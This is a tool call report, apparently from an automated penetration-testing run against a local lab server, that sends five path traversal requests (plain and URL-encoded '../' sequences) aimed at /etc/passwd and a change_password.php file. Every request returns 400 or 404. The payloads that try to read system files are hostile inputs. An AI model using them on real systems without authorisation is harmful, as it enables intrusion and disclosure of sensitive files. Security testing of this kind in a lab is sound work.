# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-7
- **Identifier**: probe_static_traversal
- **Call ID**: 3KsRW0zDCEVeJuqhbHFqFLcgM4X

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32857
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /static/../../api/change_password.php
    /static/%2e%2e%2fapi/change_password.php
    /static/../../../../etc/passwd
    /static/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /static/..%2f..%2f..%2fetc%2fpasswd
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /static/..%2f..%2f..%2fetc%2fpasswd -> Status: 404, Size: 274 bytes
[info] [4/5] /static/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 404, Size: 274 bytes
[info] [1/5] /static/../../api/change_password.php -> Status: 400, Size: 304 bytes
[info] [2/5] /static/%2e%2e%2fapi/change_password.php -> Status: 404, Size: 274 bytes
[info] [3/5] /static/../../../../etc/passwd -> Status: 400, Size: 304 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3254630139.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /static/..%2f..%2f..%2fetc%2fpasswd
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Sat, 12 Dec 2026 17:25:16 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at 127.0.0.1 Port 32857</address>
</body></html>


--- Request #4 ---
Path: /static/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Sat, 12 Dec 2026 17:25:16 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at 127.0.0.1 Port 32857</address>
</body></html>


--- Request #1 ---
Path: /static/../../api/change_password.php
Status: 400
Size: 304 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Sat, 12 Dec 2026 17:25:16 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 304

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at 127.0.0.1 Port 32857</address>
</body></html>


--- Request #2 ---
Path: /static/%2e%2e%2fapi/change_password.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Sat, 12 Dec 2026 17:25:16 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at 127.0.0.1 Port 32857</address>
</body></html>


--- Request #3 ---
Path: /static/../../../../etc/passwd
Status: 400
Size: 304 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Sat, 12 Dec 2026 17:25:16 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 304

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at 127.0.0.1 Port 32857</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /static/..%2f..%2f..%2fetc%2fpasswd                404      274       
[info] 4      /static/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd    404      274       
[info] 1      /static/../../api/change_password.php              400      304       
[info] 2      /static/%2e%2e%2fapi/change_password.php           404      274       
[info] 3      /static/../../../../etc/passwd                     400      304       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
